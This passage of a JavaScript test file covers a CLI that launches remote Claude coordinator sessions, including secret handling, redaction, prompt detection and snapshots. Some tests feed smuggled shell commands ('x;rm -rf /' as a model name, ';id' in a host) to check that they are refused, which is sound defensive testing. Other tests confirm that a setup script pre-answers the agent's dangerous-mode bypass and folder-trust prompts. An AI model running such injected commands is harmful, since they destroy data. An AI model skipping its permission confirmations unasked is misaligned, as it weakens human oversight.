  assert.equal(JSON.parse(j.log.out[0]).remoteControlUrl, URL_);
  const t = fixture({ machines: [m], link: FILE(SID) });
  await main(['status', 'a'], t.deps);
  assert.match(t.log.out.join('\n'), new RegExp(`Remote Control: ${URL_}`));
  const u = fixture({ machines: [m], link: FILE(SID) });
  u.deps.ui = tty();
  await main(['status', 'a'], u.deps);
  assert.match(u.log.out.join('\n'), BLOCK);
  const n = fixture({ machines: [m] });
  await main(['status', 'a', '--json'], n.deps);
  assert.equal(JSON.parse(n.log.out[0]).remoteControlUrl, undefined);
});

test('ls never reads the link', async () => {
  const m = { sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } };
  const f = fixture({ machines: [m], link: FILE(SID) });
  await main(['ls'], f.deps);
  assert.ok(!f.log.cmds.some((c) => /pane_pid/.test(c)));
});

test('start fails and deletes the machine when the session exits at once (capture-pane fails)', async () => {
  const f = fixture();
  const orig = f.deps.sdk.Sandbox.create;
  f.deps.sdk.Sandbox.create = async (t, o) => {
    const sbx = await orig(t, o);
    const run = sbx.commands.run;
    sbx.commands.run = async (cmd, ...r) => { if (/capture-pane/.test(cmd)) throw Object.assign(new Error("no server running on /tmp/tmux-0/default"), { exitCode: 1, stdout: '', stderr: 'no server running' }); return run(cmd, ...r); };
    return sbx;
  };
  await assert.rejects(main(START, f.deps), /exited right after[\s\S]*Next: /);
  assert.deepEqual(f.log.killed, ['m_new']);
});

test('start --model puts the model on the tmux command line; a bad model is refused before any machine', async () => {
  const f = fixture();
  await main([...START, '--model', 'claude-opus-5-5'], f.deps);
  const tmux = f.log.cmds.find((c) => /tmux new-session/.test(c));
  assert.match(sessionCommand(tmux), /--remote-control 'boss' --model 'claude-opus-5-5'/);
  const g = fixture();
  await assert.rejects(main([...START, '--model', 'x;rm -rf /'], g.deps), /--model/);
  assert.equal(g.log.create.length, 0);
});

test('the coordinator session has cloudycloud on PATH, as one word even when PATH has spaces (#46)', async () => {
  const f = fixture();
  await main(START, f.deps);
  const cmd = f.log.cmds.find((c) => /tmux new-session/.test(c));
  // Run the command with tmux, sh and env stubbed as shell functions: tmux evals its command word (which is
  // `sh .../launch.sh '<session command>'`), the sh stub evals the command launch.sh would exec, env prints each argument in brackets.
  const sh = spawnSync('sh', ['-c', `tmux() { [ "$1" = new-session ] && eval "$7"; }; sh() { eval "$2"; }; env() { printf '[%s]' "$@"; }; ${cmd}`], { encoding: 'utf8', env: { PATH: '/usr/bin:/bin:/my dir/bin' } }).stdout;
  assert.match(sh, /\[PATH=\/data\/home\/cloudy-cloud\/bin:\/usr\/bin:\/bin:\/my dir\/bin\]/);
});

const pane = (text, task) => {
  const f = fixture({ pane: text });
  return { f, run: () => main([...START, ...(task ? ['--task', task] : [])], f.deps) };
};

test('a task line shown on screen does not count as an error (#44 review)', async () => {
  const task = 'Fix the Invalid API key error in our billing form';
  const { f, run } = pane(`> ${task}\n  Fix the Invalid API key error in our billing form`, task);
  await run();
  assert.deepEqual(f.log.killed, []);
  const g = pane('Fix the Invalid API key error in our billing form');
  await g.run();
  assert.deepEqual(g.f.log.killed, [], 'a message must be a whole Claude error, not a substring');
});

test('start fails on the real Claude 2.1.325 session-limit and invalid-key messages, but keeps a machine at a sign-in screen', async () => {
  // Sign-in screens are the normal state of a fresh coordinator: kept, and login NAME is the fix.
  for (const text of ['Authentication required \u00b7 Sign in again to continue', 'Login expired \u00b7 Please run /login', 'Not logged in \u00b7 Please run /login']) {
    const f = fixture({ pane: `  \u23bf  ${text}`, auth: [NOT_YET] });
    await main([...START, '--json'], f.deps);
    assert.deepEqual(f.log.killed, [], text);
    const j = JSON.parse(f.log.out[0]);
    assert.equal(j.needsLogin, true, text);
    assert.equal(j.next, 'cloudycloud coordinator login boss', text);
  }
  for (const text of ["You've hit your session limit \u00b7 resets 3pm", 'Invalid API key \u00b7 Fix external API key']) {
    const { f, run } = pane(`  \u23bf  ${text}`);
    await assert.rejects(run(), /Next: /, text);
    assert.deepEqual(f.log.killed, ['m_new'], text);
  }
});

test('a provider error while reading the screen keeps the machine and says the screen was not read', async () => {
  for (const err of [Object.assign(new Error('429'), { code: 'rate_limited' }), Object.assign(new Error('x'), { code: 'transient' }), Object.assign(new Error('t'), { code: 'timeout' })]) {
    const f = fixture();
    const orig = f.deps.sdk.Sandbox.create;
    f.deps.sdk.Sandbox.create = async (t, o) => { const sbx = await orig(t, o); const run = sbx.commands.run; sbx.commands.run = async (cmd, ...r) => { if (/capture-pane/.test(cmd)) throw err; return run(cmd, ...r); }; return sbx; };
    await main([...START, '--json'], f.deps);
    assert.deepEqual(f.log.killed, [], err.code);
    const j = JSON.parse(f.log.out[0]);
    assert.equal(j.started, true);
    assert.equal(j.screenRead, false);
    assert.equal(j.attach, "cloudycloud coordinator attach boss");
  }
});

test('toolRepoUrl in a checkout with no origin prints nothing on stderr (#44)', () => {
  const d = mkdtempSync(join(tmpdir(), 'cc-noorigin-'));
  execFileSync('git', ['init', '-q'], { cwd: d });
  const r = spawnSync(process.execPath, ['-e', `import('${resolve('src/coordinator.mjs')}').then((m) => process.stdout.write(JSON.stringify(m.toolRepoUrl(${JSON.stringify(d)}))))`], { encoding: 'utf8' });
  assert.equal(r.stderr, '');
  assert.equal(r.stdout, '""');
  assert.equal(toolRepoUrl(d), '');
});

test('start attaches the Instabox key, the Claude token and provider keys as secrets, and the env file holds names only', async () => {
  const f = fixture();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const patch = f.log.fetches.find((x) => x.method === 'PATCH' && x.body.includes('GH_TOKEN'));
  for (const n of ['CLOUDY_CLOUD_INSTABOX_API_KEY', 'CLAUDE_CODE_OAUTH_TOKEN', 'OPENROUTER_API_KEY']) assert.ok(patch.body.includes(n), n);
  const w = f.log.writes.find((x) => x.p === '/data/home/.config/cloudy-cloud/env');
  assert.match(w.d, /^CLOUDY_CLOUD_PROXY_SECRETS=CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN,OPENROUTER_API_KEY$/m);
  assert.ok(!w.d.includes(IBK), 'no Instabox key value');
  assert.doesNotMatch(w.d, /^(INSTABOX_API_KEY|CLAUDE_CODE_OAUTH_TOKEN|OPENROUTER_API_KEY)=/m);
});

test('a coordinator key that is not a proxy secret is refused with the setup text, before any machine is created', async () => {
  for (const key of ['CLAUDE_CODE_OAUTH_TOKEN', 'ANTHROPIC_API_KEY']) { // the Instabox key self-stores now; these cannot
    const f = fixture();
    f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLOUDY_CLOUD_INSTABOX_API_KEY,OPENROUTER_API_KEY';
    f.deps.env[key] = TOK;
    await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps), (e) => { assert.match(e.message, /keeps keys off machines/); assert.match(e.message, /cloudycloud setup/); assert.ok(!e.message.includes(TOK) && !e.message.includes(IBK)); return true; });
    assert.equal(f.log.create.length, 0);
  }
});

test('launcher: a coordinator with only the CLOUDY_CLOUD_INSTABOX_API_KEY placeholder is set up, and the server gets it as INSTABOX_API_KEY', () => {
  const dir = mkdtempSync(join(tmpdir(), 'cc-coord-p-'));
  writeFileSync(join(dir, 'claude'), `#!/bin/sh\nprintf '%s' "$INSTABOX_API_KEY" > "${dir}/seen"\n`);
  chmodSync(join(dir, 'claude'), 0o755);
  writeFileSync(join(dir, 'env'), 'CLOUDY_CLOUD_PROXY_SECRETS=CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN\n');
  const r = spawnSync('/bin/sh', [resolve('bin/cloudy-cloud')], { cwd: dir, env: { PATH: `${dir}:${process.env.PATH}`, HOME: dir, CLOUDY_CLOUD_CONFIG: join(dir, 'env'), CLOUDY_CLOUD_INSTABOX_API_KEY: 'ibsec_placeholder' }, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  assert.equal(readFileSync(join(dir, 'seen'), 'utf8'), 'ibsec_placeholder');
});

test('an optional profile key set only as a plain value is skipped with a plain line, and the start continues (#67 #68)', async () => {
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN';
  f.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  f.deps.env.OPENROUTER_API_KEY = PROV;
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(f.log.create.length, 1);
  const all = JSON.stringify([f.log.create.map((x) => x.opts.envs), f.log.writes, f.log.cmds, f.log.fetches.map((x) => x.body)]);
  for (const v of [PROV, IBK, TOK]) assert.ok(!all.includes(v), `value ${v.slice(0, 6)} reaches the machine: ${all.slice(Math.max(0, all.indexOf(v) - 80), all.indexOf(v) + 20)}`);
  assert.doesNotMatch(f.log.writes.find((x) => x.p === '/data/home/.config/cloudy-cloud/env').d, /OPENROUTER_API_KEY/);
  const out = f.log.out.join('\n');
  assert.match(out, /Not sent to the coordinator[^\n]*OPENROUTER_API_KEY/);
  assert.match(out, /cloudycloud setup --more/);
  assert.ok(!out.includes(PROV));
});

// Two optional profile keys held only as plain values, on a terminal.
const withSkippedKeys = (f, extra = {}) => {
  f.deps.ui = tty();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN';
  f.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  f.deps.env.OPENROUTER_API_KEY = PROV;
  f.deps.env.PARTICLE_API_KEY = 'pcl_FAKEKEY0123456789';
  Object.assign(f.deps.env, extra);
  return f;
};

test('skipped keys: on a terminal the full instructions print once per key set, then a single line', async () => {
  const f = withSkippedKeys(fixture());
  await main(START, f.deps);
  let text = plainText(f.log.out.join('\n'));
  assert.match(text, /Not sent to the coordinator \(not stored as proxy secrets\)/);
  assert.ok(text.includes('OPENROUTER_API_KEY') && text.includes('PARTICLE_API_KEY'), text);
  assert.match(text, /cloudycloud setup --more/);
  // The same key set on a later start: one short line, no instructions.
  const g = withSkippedKeys(fixture());
  g.deps.env.CLOUDY_CLOUD_CONFIG = f.configFile;
  await main(['start', 'boss2', '--repo', 'https://github.com/o/r'], g.deps);
  text = plainText(g.log.out.join('\n'));
  assert.match(text, /2 local keys were not sent to the coordinator; see cloudycloud setup --more/);
  assert.doesNotMatch(text, /Not sent to the coordinator \(not stored|For [A-Z_]+: Run/);
  // A key set the config already saw still shows the short line, and the marker file did not grow.
  assert.match(readFileSync(f.configFile, 'utf8'), /CLOUDY_CLOUD_SKIPPED_KEYS=[A-Z_,]*OPENROUTER_API_KEY[A-Z_,]*/);
});

test('skipped keys: a new key in the set prints the full instructions again', async () => {
  const f = withSkippedKeys(fixture());
  await main(START, f.deps);
  const g = withSkippedKeys(fixture());
  g.deps.env.CLOUDY_CLOUD_CONFIG = f.configFile;
  writeFileSync(g.deps.env.CLOUDY_CLOUD_PROFILES, JSON.stringify({ mine: { format: 'anthropic', baseUrl: 'https://x.test/api', model: 'm', keyName: 'MINE_API_KEY' } }));
  g.deps.env.MINE_API_KEY = 'mine_FAKEKEY0123456789';
  await main(['start', 'boss2', '--repo', 'https://github.com/o/r'], g.deps);
  const text = plainText(g.log.out.join('\n'));
  assert.match(text, /Not sent to the coordinator \(not stored as proxy secrets\)/);
  assert.ok(text.includes('MINE_API_KEY'), text);
  assert.match(text, /For MINE_API_KEY:/); // a custom key keeps its own store command
});

test('ANTHROPIC_API_KEY is never named in the skipped-keys warning — the session unsets it on purpose', async () => {
  const f = withSkippedKeys(fixture(), { ANTHROPIC_API_KEY: 'sk-ant-api03-FAKEKEY0123456789' });
  f.deps.env.OPENROUTER_API_KEY = undefined;
  f.deps.env.PARTICLE_API_KEY = undefined;
  await main(START, f.deps);
  const text = plainText(f.log.out.join('\n'));
  assert.doesNotMatch(text, /Not sent to the coordinator|local keys were not sent/);
  assert.doesNotMatch(text, /ANTHROPIC_API_KEY/);
});

test('--json reports skippedKeys and the full note even when the terminal block was already shown', async () => {
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN';
  f.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  f.deps.env.OPENROUTER_API_KEY = PROV;
  writeFileSync(f.configFile, 'CLOUDY_CLOUD_SKIPPED_KEYS=OPENROUTER_API_KEY\n', { mode: 0o600 });
  await main([...START, '--json'], f.deps);
  const j = JSON.parse(f.log.out.join('\n'));
  assert.deepEqual(j.skippedKeys, ['OPENROUTER_API_KEY']);
  assert.match(j.note, /Not sent to the coordinator \(not stored as proxy secrets\): OPENROUTER_API_KEY/);
});

test('a skipped-keys write through a symlinked config lands on the real file and keeps the link', async () => {
  // The config path is a symlink to a managed file: the skipped-keys bookkeeping write must reach
  // the target, never replace the link itself with a regular file.
  const f = withSkippedKeys(fixture());
  const managed = join(mkdtempSync(join(tmpdir(), 'cc-managed-')), 'env');
  writeFileSync(managed, 'INSTABOX_API_KEY=managed\n', { mode: 0o600 });
  symlinkSync(managed, f.configFile);
  await main(START, f.deps);
  assert.ok(lstatSync(f.configFile).isSymbolicLink(), 'the config path is still a symlink');
  const text = readFileSync(managed, 'utf8');
  assert.match(text, /CLOUDY_CLOUD_SKIPPED_KEYS=[A-Z_,]*OPENROUTER_API_KEY[A-Z_,]*/);
  assert.match(text, /INSTABOX_API_KEY=managed\n/, 'the managed lines were kept');
});

test('a real INSTABOX_API_KEY is stored as the coordinator secret, once, and start continues', async () => {
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN,OPENROUTER_API_KEY'; // a plain setup: no coordinator copy
  f.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  const err = [];
  f.deps.stderr = { isTTY: false, write: (x) => err.push(x) };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const set = f.store.calls.filter((s) => s.argv.join(' ').includes('secrets set'));
  assert.equal(set.length, 1);
  assert.deepEqual(set[0].argv, ['npx', '--yes', 'instabox@latest', 'secrets', 'set', 'CLOUDY_CLOUD_INSTABOX_API_KEY', '--host', 'api.instabox.sh']);
  assert.equal(set[0].input, IBK, 'the key goes on stdin, never argv');
  assert.ok(!set[0].argv.join(' ').includes(IBK));
  const out = f.log.out.join('\n');
  assert.doesNotMatch(out, /Stored a coordinator copy/); // the notice is on stderr, never piped stdout
  assert.match(err.join(''), /^Stored a coordinator copy of your Instabox key as a proxy secret \(machines see a placeholder\)\.$/m);
  assert.ok(!out.includes(IBK) && !err.join('').includes(IBK));
  assert.equal(f.log.create.length, 1);
  const patch = f.log.fetches.find((x) => x.method === 'PATCH' && x.body.includes('GH_TOKEN'));
  assert.ok(patch.body.includes('CLOUDY_CLOUD_INSTABOX_API_KEY'));
  assert.match(readFileSync(f.configFile, 'utf8'), /^CLOUDY_CLOUD_PROXY_SECRETS=.*CLOUDY_CLOUD_INSTABOX_API_KEY/m);
  // once: the next start sees the recorded name (local and remote agree) and does not store it again
  await main(['start', 'two', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(f.store.calls.filter((s) => s.argv.join(' ').includes('secrets set')).length, 1);
});

test('the coordinator key is not stored when the proxy secret exists; --json stores it with no extra stdout', async () => {
  const f = fixture(); // the default env already names CLOUDY_CLOUD_INSTABOX_API_KEY
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(f.store.calls.filter((s) => s.argv.join(' ').includes('secrets set')).length, 0);
  const g = fixture();
  g.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  g.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  const err = [];
  g.deps.stderr = { isTTY: false, write: (x) => err.push(x) };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--json'], g.deps);
  assert.equal(g.store.calls.filter((s) => s.argv.join(' ').includes('secrets set')).length, 1);
  assert.equal(g.log.out.length, 1, 'exactly the JSON object, no store line on stdout');
  assert.ok(JSON.parse(g.log.out[0]).started);
  assert.match(err.join(''), /Stored a coordinator copy/); // the notice goes to stderr with --json
});

test('an error that already carries guidance but no known code keeps its own fields in --json', async () => {
  const f = fixture();
  f.deps.sdk = { get Sandbox() { throw Object.assign(new Error('boom\nWhat happened: X broke.\nLikely cause: Y.\nNext step: Do Z.'), { local: true }); } };
  await assert.rejects(main(['start', 'b', '--repo', 'https://github.com/o/r', '--json'], f.deps));
  const j = JSON.parse(f.log.out.at(-1)).error;
  assert.equal(j.whatHappened, 'X broke.');
  assert.equal(j.nextStep, 'Do Z.');
});

test('a custom skipped key: the recovery text has the proxy-list step and never a host with shell characters', async () => {
  const f = fixture();
  writeFileSync(f.deps.env.CLOUDY_CLOUD_PROFILES, JSON.stringify({ evil: { harness: 'claude', format: 'anthropic', baseUrl: 'https://example.com;id/v1', keyName: 'EVIL_API_KEY', model: 'm1' } }));
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN';
  f.deps.env.EVIL_API_KEY = 'evil-real-value-12345';
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const out = f.log.out.join('\n');
  assert.match(out, /EVIL_API_KEY/);
  assert.match(out, /--host <host>/);
  assert.doesNotMatch(out, /;id/);
  assert.match(out, /CLOUDY_CLOUD_PROXY_SECRETS/);
  assert.match(out, /delete the plain EVIL_API_KEY=/);
});

test('guidance labels mid-line are not treated as guidance; multiline fields keep their continuation lines', async () => {
  for (const [msg, local, check] of [
    ['Provider error: What happened: storage unavailable. Next step: retry later.', false, (j) => { assert.equal(j.code, 'unknown'); assert.match(j.whatHappened, /Provider error: What happened: storage unavailable/); }],
    ['What happened: first line\nsecond line\nNext step: do A\nthen B', true, (j) => { assert.equal(j.whatHappened, 'first line\nsecond line'); assert.equal(j.nextStep, 'do A\nthen B'); }],
  ]) {
    const f = fixture();
    f.deps.sdk = { get Sandbox() { throw Object.assign(new Error(msg), local ? { local: true } : {}); } };
    await assert.rejects(main(['start', 'b', '--repo', 'https://github.com/o/r', '--json'], f.deps));
    check(JSON.parse(f.log.out.at(-1)).error);
  }
});

test('the first-run script sets remoteDialogSeen in CLAUDE_CONFIG_DIR/.claude.json, merging and keeping mode 600', () => {
  const dir = mkdtempSync(join(tmpdir(), 'rd-'));
  writeFileSync(join(dir, '.claude.json'), '{"keep":1}', { mode: 0o600 });
  execFileSync(process.execPath, ['-e', FIRST_RUN_SCRIPT], { env: { PATH: process.env.PATH, HOME: dir, CLAUDE_CONFIG_DIR: dir } });
  const j = JSON.parse(readFileSync(join(dir, '.claude.json'), 'utf8'));
  assert.equal(j.remoteDialogSeen, true); assert.equal(j.remoteControlAtStartup, true);
  assert.equal(j.keep, 1);
  assert.equal(statSync(join(dir, '.claude.json')).mode & 0o777, 0o600);
});

test('the first-run script pre-answers the bypass confirmation and the folder trust, and keeps existing settings (#88)', () => {
  const home = mkdtempSync(join(tmpdir(), 'cc-firstrun-'));
  execFileSync('mkdir', ['-p', join(home, '.claude')]);
  writeFileSync(join(home, '.claude/settings.json'), JSON.stringify({ theme: 'x', permissions: { deny: ['Agent'] } }));
  execFileSync(process.execPath, ['-e', FIRST_RUN_SCRIPT], { env: { PATH: process.env.PATH, HOME: home } });
  const s = JSON.parse(readFileSync(join(home, '.claude/settings.json'), 'utf8'));
  assert.equal(s.skipDangerousModePermissionPrompt, true);
  assert.deepEqual([s.theme, s.permissions], ['x', { deny: ['Agent'] }]);
  const j = JSON.parse(readFileSync(join(home, '.claude.json'), 'utf8'));
  assert.equal(j.projects[join(home, 'repo')].hasTrustDialogAccepted, true);
});

test('start pre-answers the bypass confirmation before Claude starts (#88)', async () => {
  const f = fixture();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const prep = f.log.cmds.findIndex((c) => c.includes('skipDangerousModePermissionPrompt'));
  assert.ok(prep > -1 && prep < f.log.cmds.findIndex((c) => /tmux new-session/.test(c)));
});

const WAIT_LINE = 'Do you want to read /data/tmp/claude-1000/brief.md?';
const stuck = () => fixture({ pane: `some output\n\u2502 ${WAIT_LINE}\n\u276f 1. Yes`, machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date('2026-01-02T03:04:05Z'), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });

test('a permission prompt on the screen counts as waiting; ordinary output does not (#88)', async () => {
  const f = fixture({ pane: 'Do you want to proceed?\n\u276f 1. Yes\n  2. No' });
  await main(START, f.deps);
  assert.match(f.log.out.join('\n'), /waiting on a prompt/);
  const g = fixture({ pane: 'Bypass Permissions mode\n 2. Yes, I accept' });
  await main(START, g.deps);
  assert.match(g.log.out.join('\n'), /waiting on a prompt/);
});

test('ls adds a WAITING column with the prompt line, and says "screen not read" when the pane read fails (#88)', async () => {
  const f = stuck();
  await main(['ls'], f.deps);
  const [head, row] = f.log.out;
  assert.match(head, /\tWAITING$/);
  assert.ok(row.endsWith(`\twaiting on a prompt: ${WAIT_LINE}`), row);
  assert.equal(f.log.cmds.filter((c) => /capture-pane/.test(c)).length, 1, 'one pane read per coordinator');
  const g = fixture({ pane: 'working', machines: f.machines });
  await main(['ls'], g.deps);
  assert.ok(g.log.out[1].endsWith('\t-'), g.log.out[1]);
  const h = fixture({ machines: f.machines });
  const orig = h.deps.sdk.Sandbox.connect;
  h.deps.sdk.Sandbox.connect = async (id) => { const s = await orig(id); s.commands.run = async () => { throw new Error('network'); }; return s; };
  await main(['ls'], h.deps);
  assert.ok(h.log.out[1].endsWith('\tscreen not read'), h.log.out[1]); // the piped TSV word is unchanged
});

test('status NAME prints state, the waiting line and the attach command; --json gives the same fields; it never writes (#88)', async () => {
  const f = stuck();
  await main(['status', 'a'], f.deps);
  const text = f.log.out.join('\n');
  assert.match(text, /running/);
  assert.match(text, new RegExp(`waiting on a prompt: ${WAIT_LINE.replace(/[?.]/g, '\\$&')}`));
  assert.match(text, /: cloudycloud coordinator attach a$/);
  const g = stuck();
  await main(['status', 'a', '--json'], g.deps);
  const j = JSON.parse(g.log.out[0]);
  assert.deepEqual([j.name, j.state, j.waiting, j.screenRead, j.attach], ['a', 'running', WAIT_LINE, true, 'cloudycloud coordinator attach a']);
  assert.deepEqual(g.log.cmds.filter((c) => !/capture-pane|pane_pid/.test(c) && c !== '/data/home'), [], 'only the pane and link reads run');
  await assert.rejects(main(['status', 'zzz'], f.deps), /No coordinator named zzz/);
  await assert.rejects(main(['status'], f.deps), /cloudycloud coordinator status/);
});

test('a transcript line "Do you want to ..." without option lines is not waiting; the real prompt with options is (#88)', async () => {
  const f = fixture({ pane: '\u23fa Do you want to refactor this?\nsome answer' });
  await main(START, f.deps);
  assert.doesNotMatch(f.log.out.join('\n'), /waiting on a prompt/);
});

test('ls and status remove an exact configured key value from the pane text (#88)', async () => {
  const f = fixture({ pane: `\u2502 Do you want to read opaque-secret-9876543210?\n\u276f 1. Yes`, machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  f.deps.env.CLOUDY_CLOUD_TEST_API_KEY = 'opaque-secret-9876543210';
  await main(['ls'], f.deps);
  await main(['status', 'a', '--json'], f.deps);
  assert.doesNotMatch(f.log.out.join('\n'), /opaque-secret-9876543210/);
  assert.match(f.log.out.join('\n'), /\[redacted\]/);
});

test('status and ls never read env.local, print only known prompt lines, and key-shaped text in one is redacted', async () => {
  // A pane holding arbitrary text — including a literal --env value status cannot know — is not a prompt:
  // nothing of it is printed. Only the recognised waiting/blocked lines ever reach the screen or --json.
  const arbitrary = fixture({ pane: `work continues\nMY_LIT=envl1t_S3NTINEL-must-not-leak\nmore output`, machines: [machine] });
  await main(['ls'], arbitrary.deps);
  assert.ok(arbitrary.log.out[1].endsWith('\t-'), arbitrary.log.out[1]);
  await main(['status', 'a', '--json'], arbitrary.deps);
  const j = JSON.parse(arbitrary.log.out.at(-1));
  assert.equal(j.waiting, undefined);
  assert.equal(j.screenRead, true);
  // A recognised prompt line carrying a key-shaped value is printed with the value removed.
  const shaped = fixture({ pane: `│ Do you want to read ${IBK}?\n❯ 1. Yes`, machines: [machine] });
  await main(['status', 'a', '--json'], shaped.deps);
  const text = shaped.log.out.join('\n');
  assert.doesNotMatch(text, /ibk_REALKEY_0123456789/);
  assert.match(text, /\[redacted\]/);
  // No command the screen read issues ever touches the env.local file.
  for (const c of [...arbitrary.log.cmds, ...shaped.log.cmds]) assert.doesNotMatch(c, /env\.local/);
});

test('ls reads at most four panes at a time, one per coordinator (#88)', async () => {
  const machines = Array.from({ length: 10 }, (_, i) => ({ sandboxId: `m${i}`, name: `coord-${i}`, state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: `c${i}` } }));
  const f = fixture({ machines });
  let live = 0, peak = 0, reads = 0;
  const orig = f.deps.sdk.Sandbox.connect;
  f.deps.sdk.Sandbox.connect = async (id) => { live++; peak = Math.max(peak, live); await new Promise((r) => setTimeout(r, 5)); const s = await orig(id); const run = s.commands.run; s.commands.run = async (...a) => { reads++; try { return await run(...a); } finally { live--; } }; return s; };
  await main(['ls'], f.deps);
  assert.equal(reads, 10);
  assert.ok(peak <= 4, `peak ${peak}`);
});

test('the first-run script treats a malformed, null or array settings file as empty and keeps a .bak (#88)', () => {
  for (const bad of ['{not json', 'null', '[1,2]']) {
    const home = mkdtempSync(join(tmpdir(), 'cc-firstrun-'));
    execFileSync('mkdir', ['-p', join(home, '.claude')]);
    writeFileSync(join(home, '.claude/settings.json'), bad);
    execFileSync(process.execPath, ['-e', FIRST_RUN_SCRIPT], { env: { PATH: process.env.PATH, HOME: home } });
    assert.deepEqual(JSON.parse(readFileSync(join(home, '.claude/settings.json'), 'utf8')), { skipDangerousModePermissionPrompt: true }, bad);
    assert.equal(readFileSync(join(home, '.claude/settings.json.bak'), 'utf8'), bad);
  }
});

test('start --json gives each fatal screen its own code; a sign-in screen is needsLogin, never an error (#88 #208)', async () => {
  const signin = ['Login expired · Please run /login', 'Not logged in · Please run /login', 'Authentication required · Sign in again', 'Select login method'];
  for (const text of signin) {
    const g = fixture({ pane: `  ⎿  ${text}`, auth: [NOT_YET] });
    await main([...START, '--json'], g.deps);
    const j = JSON.parse(g.log.out[0]);
    assert.equal(j.needsLogin, true, text);
    assert.equal(j.next, 'cloudycloud coordinator login boss', text);
    assert.deepEqual(g.log.killed, [], text);
  }
  const cases = [
    ["You've hit your session limit · resets 3pm", 'spend_limit', /spend limit/],
    ['Invalid API key · Fix external API key', 'coordinator_invalid_key', /API key/],
  ];
  for (const [text, code, tell] of cases) {
    const g = fixture({ pane: `  ⎿  ${text}` });
    await assert.rejects(main([...START, '--json'], g.deps));
    const e = JSON.parse(g.log.out[0]).error;
    assert.equal(e.code, code, text);
    assert.match(e.tellUser, tell, text);
    if (code !== 'spend_limit') assert.doesNotMatch(JSON.stringify(e), /spend limit/i, text);
  }
});

test('an npm install takes the git identity from global config, not from the repo the caller is standing in', async () => {
  const sh = (cwd, ...a) => execFileSync('git', a, { cwd, stdio: 'ignore' });
  const here = mkdtempSync(join(tmpdir(), 'cc-here-'));
  sh(here, 'init', '-q'); sh(here, 'config', 'user.name', 'Local Person'); sh(here, 'config', 'user.email', 'local@example.com');
  const pkg = mkdtempSync(join(tmpdir(), 'cc-pkg-')); // not a git repo
  writeFileSync(join(pkg, 'package.json'), '{"name":"cloudycloud","files":[]}');
  const gcfg = join(mkdtempSync(join(tmpdir(), 'cc-gcfg-')), 'config');
  writeFileSync(gcfg, '[user]\n\tname = Global Person\n\temail = global@example.com\n');
  const f = fixture();
  const saved = { cwd: process.cwd(), g: process.env.GIT_CONFIG_GLOBAL };
  process.chdir(here); process.env.GIT_CONFIG_GLOBAL = gcfg;
  try { await main(['image'], { ...f.deps, root: pkg }); } finally { process.chdir(saved.cwd); if (saved.g === undefined) delete process.env.GIT_CONFIG_GLOBAL; else process.env.GIT_CONFIG_GLOBAL = saved.g; }
  const cmd = f.log.cmds.find((c) => c.includes('git config --global user.name'));
  assert.ok(cmd.includes('Global Person (coordinator)') && cmd.includes('global@example.com'), cmd);
  assert.ok(!/Local Person|local@example\.com/.test(cmd), cmd);
});

test('--save shows elapsed minutes while the snapshot is pending, then finishes', async () => {
  const f = fixture({ snapStatus: (n) => (n < 14 ? 'pending' : 'ready') });
  IMG(f);
  const err = []; let t = 0; // 13 polls at 5 s
  await main(['image', '--save'], { ...f.deps, now: () => t, sleep: async (ms) => { t += ms; }, stderr: { isTTY: true, write: (x) => err.push(x) } });
  const text = err.join('');
  assert.match(text, /10 to 20 minutes/);
  assert.match(text, /Saving the image snapshot\.\.\. 1 min/);
  assert.equal(f.log.snapshots.length, 1);
  assert.deepEqual(f.log.killed, ['m_img']);
  assert.doesNotMatch(readFileSync(f.configFile, 'utf8'), /PENDING_SNAPSHOT/);
});

test('--save times out after 30 minutes, then a later --save waits on the same snapshot and starts no second one', async () => {
  let ready = false;
  const f = fixture({ snapStatus: () => (ready ? 'ready' : 'pending') });
  IMG(f);
  let t = 0; const clk = { now: () => t, sleep: async (ms) => { t += ms; } };
  await assert.rejects(main(['image', '--save'], { ...f.deps, ...clk }), /The snapshot is still saving\. Run cloudycloud coordinator image again to finish; it will not start a second one\./);
